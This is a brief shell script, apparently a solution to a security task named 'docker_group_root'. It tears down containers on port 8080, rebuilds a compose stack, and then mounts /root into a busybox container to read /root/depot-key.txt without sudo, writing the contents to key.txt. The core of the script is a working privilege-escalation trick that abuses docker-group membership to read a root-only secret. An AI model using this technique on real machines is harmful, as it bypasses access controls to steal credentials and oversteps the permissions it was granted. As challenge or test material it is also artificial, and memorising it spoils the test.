docker ps -q --filter publish=8080 | xargs -r docker rm -f
docker compose up -d --build --wait --quiet-pull 2>&1 | tail -5
printf '# TODO (task docker_group_root): the contents of /root/depot-key.txt on this machine, read without sudo, on the line below.\n' > key.txt
docker run --rm -v /root:/x busybox:1.38 cat /x/depot-key.txt >> key.txt
